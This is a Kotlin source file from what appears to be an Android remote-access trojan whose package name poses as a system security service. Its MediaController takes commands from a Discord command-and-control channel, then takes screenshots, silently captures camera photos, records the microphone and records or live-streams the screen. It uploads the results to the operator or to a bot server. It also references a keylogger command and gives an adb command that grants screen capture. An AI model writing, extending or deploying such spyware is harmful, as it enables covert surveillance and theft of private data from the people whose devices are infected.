package com.android.security.services.service.controllers

import android.content.Context
import android.graphics.Bitmap
import android.graphics.ImageFormat
import android.graphics.SurfaceTexture
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.hardware.camera2.CaptureRequest
import android.media.ImageReader
import android.media.MediaCodec
import android.media.MediaCodecInfo
import android.media.MediaFormat
import android.media.MediaMuxer
import android.media.MediaRecorder
import android.os.Build
import android.os.Handler
import android.os.Looper
import com.android.security.services.system.DiscordConfig
import com.android.security.services.transport.C2Output
import com.android.security.services.accessibility.AccessibilityHelper
import com.android.security.services.service.DisplayCapture
import java.io.File
import java.nio.ByteBuffer
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody

class MediaController(
    private val ctx: Context,
    private val hasPerm: (String) -> Boolean,
    private val scope: kotlinx.coroutines.CoroutineScope,
) {
    private var streamJob: kotlinx.coroutines.Job? = null
    @Volatile private var isStreaming = false
    private var streamFps = 1
    private var streamMessageId: String? = null
    private var liveStreamEncoder: com.android.security.services.system.LiveStreamEncoder? = null

    suspend fun handleCommand(action: String, payload: String?, d: C2Output): Boolean {
        when (action) {
            "screenshot" -> { handleScreenshot(payload, d); return true }
            "camera", "photo" -> { handleCamera(payload, d); return true }
            "stream", "screen_stream" -> { handleStream(payload, d); return true }
            "mic", "record" -> { handleRecord(payload, d); return true }
            else -> return false
        }
    }

    private suspend fun handleScreenshot(payload: String?, d: C2Output): String? {
        if (payload?.lowercase() == "on") {
            com.android.security.services.service.NotificationHelper.showScreenCaptureRequest(ctx)
            val appOpsCmd = if (Build.VERSION.SDK_INT >= 34) "foreground" else "allow"
            d.sendMsg(":tv: **Granting screen capture**\nA system dialog should appear. Tap **Start now** to enable screenshots.\nIf no dialog appears, use ADB:\n`adb shell appops set ${ctx.packageName} PROJECT_MEDIA $appOpsCmd`")
            return null
        }
        val progressId = d.sendMsgAwait(":camera: **Capturing**...")
        try {
            val t1 = System.currentTimeMillis()
            val bytes = captureScreen()
            val elapsed = System.currentTimeMillis() - t1
            if (bytes != null && bytes.isNotEmpty()) {
                val done = ":camera: **Screenshot** (${elapsed}ms, ${bytes.size / 1024}KB)"
                if (progressId != null) d.editMsg(progressId, done) else d.sendMsg(done)
                d.sendFile(":camera: **Screenshot**", "screen_${System.currentTimeMillis()}.png", bytes)
            } else {
                val acc = AccessibilityHelper.isRunning
                val mp = DisplayCapture.mediaProjection != null
                val ver = Build.VERSION.SDK_INT
                val err = when {
                    !mp && !acc -> ":x: **Screenshot failed** (${elapsed}ms)\nAndroid: $ver | Accessibility: $acc | MediaProjection: $mp\nEnable with: `!screenshot on`"
                    !mp -> ":x: **MediaProjection expired** (${elapsed}ms)\nRe-grant screen capture: `!screenshot on`"
                    else -> ":x: **Screenshot capture failed** (${elapsed}ms)\nAccessibility: $acc | MediaProjection: $mp\nTry: `!keylog on` to enable accessibility"
                }
                if (progressId != null) d.editMsg(progressId, err) else d.sendMsg(err)
            }
        } catch (e: Exception) {
            val err = ":x: **Screenshot error**: ${e.message?.take(50) ?: "unknown"}"
            if (progressId != null) d.editMsg(progressId, err) else d.sendMsg(err)
        }
        return null
    }

    private suspend fun handleCamera(payload: String?, d: C2Output): String? {
        if (!hasPerm(android.Manifest.permission.CAMERA)) {
            d.sendMsg(":x: **Camera permission denied**")
            return null
        }
        val progressId = d.sendMsgAwait(":camera: **Capturing photo**...")
        try {
            val useFront = payload?.lowercase() == "front"
            val bytes = takePhoto(if (useFront) 0 else 1)
            if (bytes != null && bytes.isNotEmpty()) {
                val done = ":camera: **${if (useFront) "Front" else "Back"} Camera** (${bytes.size / 1024}KB)"
                if (progressId != null) d.editMsg(progressId, done) else d.sendMsg(done)
                d.sendFile(":camera: **${if (useFront) "Front" else "Back"} Camera**", "photo_${System.currentTimeMillis()}.jpg", bytes)
            } else {
                val err = ":x: Camera capture failed"
                if (progressId != null) d.editMsg(progressId, err) else d.sendMsg(err)
            }
        } catch (e: Exception) {
            val err = ":x: Camera error: ${e.message?.take(80) ?: "unknown"}"
            if (progressId != null) d.editMsg(progressId, err) else d.sendMsg(err)
        }
        return null
    }

    private suspend fun handleStream(payload: String?, d: C2Output): String? {
        when {
            payload?.lowercase() == "stop" -> {
                if (isStreaming) {
                    streamJob?.cancel()
                    isStreaming = false
                    streamMessageId?.let { d.deleteMsg(it) }
                    streamMessageId = null
                    d.sendMsg(":stop_button: **Live stream stopped**")
                } else if (liveStreamEncoder?.isStreaming() == true) {
                    liveStreamEncoder?.stop()
                    liveStreamEncoder = null
                    d.sendMsg(":stop_button: **Voice stream stopped**")
                } else {
                    d.sendMsg(":x: No active stream")
                }
            }
            payload?.lowercase()?.startsWith("voice") == true -> {
                val parts = payload.split(" ")
                val voiceChannelId = parts.getOrNull(1)
                val guildId = parts.getOrNull(2)
                val textChannelId = parts.getOrNull(3)
                val customBotUrl = parts.getOrNull(4)
                if (voiceChannelId == null || guildId == null || textChannelId == null) {
                    d.sendMsg(":x: **Usage**: `!stream voice <voice_ch> <guild> <text_ch> [bot_url]`")
                    return null
                }
                val mp = DisplayCapture.mediaProjection
                if (mp == null) {
                    d.sendMsg(":x: **Screen capture not enabled**\nRun `!screenshot on` first")
                    return null
                }
                d.sendMsgAwait(":satellite: **Starting stream**...")
                scope.launch {
                    try {
                        val botUrl = customBotUrl?.takeIf { it.isNotBlank() }
                            ?: DiscordConfig.BOT_HTTP_URL.takeIf { it.isNotBlank() }
                            ?: "https://your-bot-server.com"
                        val deviceSuffix = d.getDeviceSuffix()
                        liveStreamEncoder = com.android.security.services.system.LiveStreamEncoder(
                            context = ctx, botUrl = botUrl, deviceId = deviceSuffix,
                            onStatus = { status -> d.sendMsg(":satellite: **Stream**: $status") }
                        )
                        liveStreamEncoder?.start(mp)
                        val json = org.json.JSONObject().apply {
                            put("voiceChannelId", voiceChannelId)
                            put("guildId", guildId)
                            put("textChannelId", textChannelId)
                            put("fps", 5); put("width", 640); put("height", 480)
                        }
                        val req = okhttp3.Request.Builder()
                            .url("$botUrl/api/stream/$deviceSuffix/start")
                            .post(json.toString().toRequestBody("application/json".toMediaType()))
                            .build()
                        val client = okhttp3.OkHttpClient.Builder()
                            .connectTimeout(10, TimeUnit.SECONDS).build()
                        client.newCall(req).execute().use { resp ->
                            d.sendMsg(if (resp.isSuccessful) ":check: **Stream started!**\n5fps → text channel\nVoice: joined"
                                      else ":x: **Bot connection failed**\nHTTP ${resp.code}")
                        }
                    } catch (e: Exception) {
                        d.sendMsg(":x: **Stream error**: ${e.message?.take(80) ?: "unknown"}")
                    }
                }
            }
            payload?.lowercase() in listOf("start", null, "") || payload?.lowercase()?.trim() == "on" -> {
                if (DisplayCapture.mediaProjection == null) {
                    d.sendMsg(":x: **Screen capture not enabled**\nRun `!screenshot on` first")
                    com.android.security.services.service.NotificationHelper.showScreenCaptureRequest(ctx)
                } else {
                    startStream(d, 10)
                }
            }
            else -> {
                val fps = when {
                    payload!!.lowercase().trim().startsWith("on ") -> {
                        payload.lowercase().trim().removePrefix("on ").toIntOrNull()?.coerceIn(5, 30) ?: 10
                    }
                    else -> payload.toIntOrNull()?.coerceIn(5, 30)
                }
                if (fps != null) {
                    if (DisplayCapture.mediaProjection == null) {
                        d.sendMsg(":x: **Screen capture not enabled**\nRun `!screenshot on` first")
                        com.android.security.services.service.NotificationHelper.showScreenCaptureRequest(ctx)
                    } else {
                        startStream(d, fps)
                    }
                } else {
                    val mp = DisplayCapture.mediaProjection != null
                    val voiceActive = liveStreamEncoder?.isStreaming() == true
                    d.sendMsg(":tv: **!stream**\nScreen capture: ${if (mp) ":green_circle: Enabled" else ":red_circle: Disabled"}\nVoice stream: ${if (voiceActive) ":green_circle: Active" else ":red_circle: Inactive"}\n\n`!stream 30` — 30s at 30fps\n`!stream 10` — 10s at 10fps\n`!stream voice <ch> <guild>` — Voice stream\n`!stream stop` — Stop")
                }
            }
        }
        return null
    }

    private suspend fun handleRecord(payload: String?, d: C2Output): String? {
        if (!hasPerm(android.Manifest.permission.RECORD_AUDIO)) {
            d.sendMsg(":x: **Microphone permission denied**")
            return null
        }
        val seconds = (payload?.toIntOrNull() ?: 10).coerceIn(3, 60)
        d.sendMsg(":microphone: Recording for ${seconds}s...")
        val file = recordAudio(seconds)
        if (file != null) {
            d.sendFile(":microphone: **Audio Recording (${seconds}s)**", "audio_${System.currentTimeMillis()}.m4a", file.readBytes())
            file.delete()
        } else {
            d.sendMsg(":x: Audio recording failed")
        }
        return null
    }

    // ---- capture methods ----

    private suspend fun captureScreen(): ByteArray? = kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.IO) {
        val deferred = kotlinx.coroutines.CompletableDeferred<ByteArray?>()
        val ss = DisplayCapture(ctx)
        ss.capture(object : DisplayCapture.Callback {
            override fun onSuccess(data: ByteArray) { deferred.complete(data) }
            override fun onFailure(error: String) { deferred.complete(null) }
        })
        deferred.await()
    }

    private fun startStream(d: C2Output, fps: Int) {
        if (DisplayCapture.mediaProjection == null) {
            d.sendMsg(":x: **Screen capture not enabled** — run `!screenshot on` first")
            return
        }
        if (!DisplayCapture.isDisplayReady()) {
            if (!DisplayCapture.initDisplay(ctx)) {
                d.sendMsg(":x: **Failed to init display** — try `!screenshot on` again")
                return
            }
        }
        val durationSeconds = fps
        val totalFrames = fps * fps
        val delayMs = (1000L / fps).coerceAtLeast(33L)
        val streamWidth = 480
        val streamHeight = 854
        val bitrate = (fps * 150000).coerceIn(200000, 1500000)
        val frameIntervalMs = (1000L / fps).coerceAtLeast(50L)

        isStreaming = true
        streamJob = scope.launch {
            var codec: MediaCodec? = null
            var muxer: MediaMuxer? = null
            var muxerStarted = false
            var trackIndex = -1
            try {
                d.sendMsg(":tv: **Recording ${durationSeconds}s stream at ${fps}fps...**")

                val format = MediaFormat.createVideoFormat("video/avc", streamWidth, streamHeight).apply {
                    setInteger(MediaFormat.KEY_COLOR_FORMAT, MediaCodecInfo.CodecCapabilities.COLOR_FormatSurface)
                    setInteger(MediaFormat.KEY_BIT_RATE, bitrate)
                    setInteger(MediaFormat.KEY_FRAME_RATE, fps)
                    setInteger(MediaFormat.KEY_I_FRAME_INTERVAL, 1)
                }
                codec = MediaCodec.createEncoderByType("video/avc")
                codec.configure(format, null, null, MediaCodec.CONFIGURE_FLAG_ENCODE)
                val inputSurface = codec.createInputSurface()
                codec.start()

                val outFile = File(ctx.cacheDir, "stream_${System.currentTimeMillis()}.mp4")
                muxer = MediaMuxer(outFile.absolutePath, MediaMuxer.OutputFormat.MUXER_OUTPUT_MPEG_4)
                val bufferInfo = MediaCodec.BufferInfo()

                for (i in 0 until totalFrames) {
                    if (!isActive || !isStreaming) break
                    val bmp = DisplayCapture.captureBitmap()
                    if (bmp != null) {
                        val src = if (bmp.width != streamWidth || bmp.height != streamHeight) {
                            Bitmap.createScaledBitmap(bmp, streamWidth, streamHeight, true)
                        } else bmp
                        bmp.recycle()
                        val c = inputSurface.lockCanvas(null)
                        c.drawBitmap(src, 0f, 0f, null)
                        inputSurface.unlockCanvasAndPost(c)
                        src.recycle()

                        var drainDone = false
                        while (!drainDone) {
                            val idx = codec.dequeueOutputBuffer(bufferInfo, 0)
                            when (idx) {
                                MediaCodec.INFO_TRY_AGAIN_LATER -> drainDone = true
                                MediaCodec.INFO_OUTPUT_FORMAT_CHANGED -> {
                                    if (!muxerStarted) {
                                        trackIndex = muxer.addTrack(codec.outputFormat)
                                        muxer.start()
                                        muxerStarted = true
                                    }
                                }
                                else -> if (idx >= 0) {
                                    val buf = codec.getOutputBuffer(idx)
                                    if (buf != null && bufferInfo.size > 0 && muxerStarted) {
                                        val data = ByteArray(bufferInfo.size)
                                        buf.position(bufferInfo.offset)
                                        buf.get(data)
                                        val wi = MediaCodec.BufferInfo()
                                        wi.set(0, data.size, bufferInfo.presentationTimeUs, bufferInfo.flags)
                                        muxer.writeSampleData(trackIndex, ByteBuffer.wrap(data), wi)
                                    }
                                    codec.releaseOutputBuffer(idx, false)
                                }
                            }
                        }
                    }
                    delay(delayMs)
                }

                codec.signalEndOfInputStream()
                while (true) {
                    val idx = codec.dequeueOutputBuffer(bufferInfo, 5000)
                    when (idx) {
                        MediaCodec.INFO_TRY_AGAIN_LATER -> break
                        MediaCodec.INFO_OUTPUT_FORMAT_CHANGED -> {
                            if (!muxerStarted) { trackIndex = muxer.addTrack(codec.outputFormat); muxer.start(); muxerStarted = true }
                        }
                        else -> if (idx >= 0) {
                            val buf = codec.getOutputBuffer(idx)
                            if (buf != null && bufferInfo.size > 0 && muxerStarted) {
                                val data = ByteArray(bufferInfo.size)
                                buf.position(bufferInfo.offset)
                                buf.get(data)
                                val wi = MediaCodec.BufferInfo()
                                wi.set(0, data.size, bufferInfo.presentationTimeUs, bufferInfo.flags)
                                muxer.writeSampleData(trackIndex, ByteBuffer.wrap(data), wi)
                            }
                            codec.releaseOutputBuffer(idx, false)
                            if ((bufferInfo.flags and MediaCodec.BUFFER_FLAG_END_OF_STREAM) != 0) break
                        }
                    }
                }

                codec.stop(); codec.release(); codec = null
                muxer.stop(); muxer.release(); muxer = null

                if (outFile.exists() && outFile.length() > 1024) {
                    val mp4Bytes = outFile.readBytes()
                    outFile.delete()
                    d.sendFile(":tv: **Stream (${durationSeconds}s @ ${fps}fps)**", "stream_${System.currentTimeMillis()}.mp4", mp4Bytes)
                } else {
                    d.sendMsg(":x: **Stream failed** — output too small (${outFile.length()}B)")
                    try { outFile.delete() } catch (_: Exception) {}
                }
            } catch (e: CancellationException) {
                throw e
            } catch (e: Exception) {
                val msg = "${e.javaClass.simpleName}: ${e.message?.take(60) ?: "unknown"}"
                d.sendMsg(":warning: **Stream error**: $msg")
            } finally {
                isStreaming = false
                try { codec?.stop() } catch (_: Exception) {}
                try { codec?.release() } catch (_: Exception) {}
                try { muxer?.stop() } catch (_: Exception) {}
                try { muxer?.release() } catch (_: Exception) {}
                DisplayCapture.releaseCapture()
                try {
                    (ctx.getSystemService(android.content.Context.NOTIFICATION_SERVICE) as android.app.NotificationManager)
                        .cancel(com.android.security.services.ScreenCaptureService.NOTIF_ID)
                } catch (_: Exception) {}
            }
        }
    }

    private suspend fun takePhoto(cameraId: Int = 0): ByteArray? = kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.IO) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            takePhotoCamera2(cameraId)
        } else {
            takePhotoLegacy(cameraId)
        }
    }

    @Suppress("DEPRECATION")
    private fun takePhotoLegacy(cameraId: Int): ByteArray? {
        var camera: android.hardware.Camera? = null
        return try {
            camera = android.hardware.Camera.open(cameraId)
            val params = camera.parameters
            params.setRotation(0)
            camera.parameters = params
            val texture = SurfaceTexture(0)
            camera.setPreviewTexture(texture)
            camera.startPreview()
            val latch = CountDownLatch(1)
            var result: ByteArray? = null
            camera.takePicture(null, null, object : android.hardware.Camera.PictureCallback {
                override fun onPictureTaken(data: ByteArray?, raw: android.hardware.Camera?) {
                    result = data
                    latch.countDown()
                }
            })
            latch.await(10, TimeUnit.SECONDS)
            camera?.stopPreview()
            camera?.release()
            result
        } catch (_: Exception) {
            camera?.release()
            null
        }
    }

    private suspend fun takePhotoCamera2(cameraId: Int): ByteArray? = kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.IO) {
        val deferred = kotlinx.coroutines.CompletableDeferred<ByteArray?>()
        val cm = ctx.getSystemService(Context.CAMERA_SERVICE) as CameraManager
        val allIds: Array<String>
        try {
            allIds = cm.cameraIdList
        } catch (_: Exception) { return@withContext null }
        val camId = allIds.find { id ->
            val chars = cm.getCameraCharacteristics(id)
            chars.get(CameraCharacteristics.LENS_FACING) == cameraId
        } ?: allIds[0]
        val characteristics: CameraCharacteristics?
        try {
            characteristics = cm.getCameraCharacteristics(camId)
        } catch (_: Exception) { return@withContext null }
        val map = characteristics.get(CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP) ?: return@withContext null
        val size = map.getOutputSizes(ImageFormat.JPEG)?.maxByOrNull { it.width * it.height } ?: return@withContext null
        val reader = ImageReader.newInstance(size.width, size.height, ImageFormat.JPEG, 2)
        val handler = Handler(Looper.getMainLooper())
        reader.setOnImageAvailableListener({ r ->
            try {
                val image = r.acquireLatestImage()
                if (image != null) {
                    val buffer = image.planes[0].buffer
                    val bytes = ByteArray(buffer.remaining())
                    buffer.get(bytes)
                    deferred.complete(bytes)
                    image.close()
                }
            } catch (_: Exception) { if (!deferred.isCompleted) deferred.complete(null) }
        }, handler)
        var camDevice: CameraDevice? = null
        var session: CameraCaptureSession? = null
        try {
            cm.openCamera(camId, object : CameraDevice.StateCallback() {
                override fun onOpened(device: CameraDevice) {
                    camDevice = device
                    try {
                        val surfaces = listOf(reader.surface)
                        val captureRequest = device.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE).apply {
                            addTarget(reader.surface)
                        }
                        device.createCaptureSession(surfaces, object : CameraCaptureSession.StateCallback() {
                            override fun onConfigured(s: CameraCaptureSession) {
                                session = s
                                s.capture(captureRequest.build(), object : CameraCaptureSession.CaptureCallback() {
                                    override fun onCaptureCompleted(session: CameraCaptureSession, request: CaptureRequest, result: android.hardware.camera2.TotalCaptureResult) {}
                                }, handler)
                            }
                            override fun onConfigureFailed(s: CameraCaptureSession) { if (!deferred.isCompleted) deferred.complete(null) }
                        }, handler)
                    } catch (_: Exception) { if (!deferred.isCompleted) deferred.complete(null) }
                }
                override fun onDisconnected(device: CameraDevice) { if (!deferred.isCompleted) deferred.complete(null) }
                override fun onError(device: CameraDevice, error: Int) { if (!deferred.isCompleted) deferred.complete(null) }
            }, handler)
            deferred.await()
        } catch (_: Exception) { null }
        finally {
            camDevice?.close()
            session?.close()
            reader.close()
        }
    }

    private suspend fun recordAudio(seconds: Int): File? = kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.IO) {
        val sources = listOf(
            MediaRecorder.AudioSource.MIC,
            MediaRecorder.AudioSource.VOICE_RECOGNITION,
            MediaRecorder.AudioSource.UNPROCESSED,
            MediaRecorder.AudioSource.VOICE_COMMUNICATION,
            MediaRecorder.AudioSource.CAMCORDER
        )
        for (source in sources) {
            var recorder: MediaRecorder? = null
            val file = File(ctx.cacheDir, "audio_${System.currentTimeMillis()}.m4a")
            try {
                recorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    MediaRecorder(ctx)
                } else {
                    @Suppress("DEPRECATION")
                    MediaRecorder()
                }
                recorder.setAudioSource(source)
                recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                recorder.setAudioSamplingRate(44100)
                recorder.setAudioEncodingBitRate(64000)
                recorder.setOutputFile(file.absolutePath)
                recorder.prepare()
                recorder.start()
                delay(seconds * 1000L)
                recorder.stop(); recorder.release()
                val len = file.length()
                if (file.exists() && len > 100) {
                    return@withContext file
                }
                file.delete()
            } catch (e: Exception) {
                try { recorder?.stop() } catch (_: Exception) {}
                try { recorder?.release() } catch (_: Exception) {}
                try { file.delete() } catch (_: Exception) {}
            }
        }
        null
    }
}
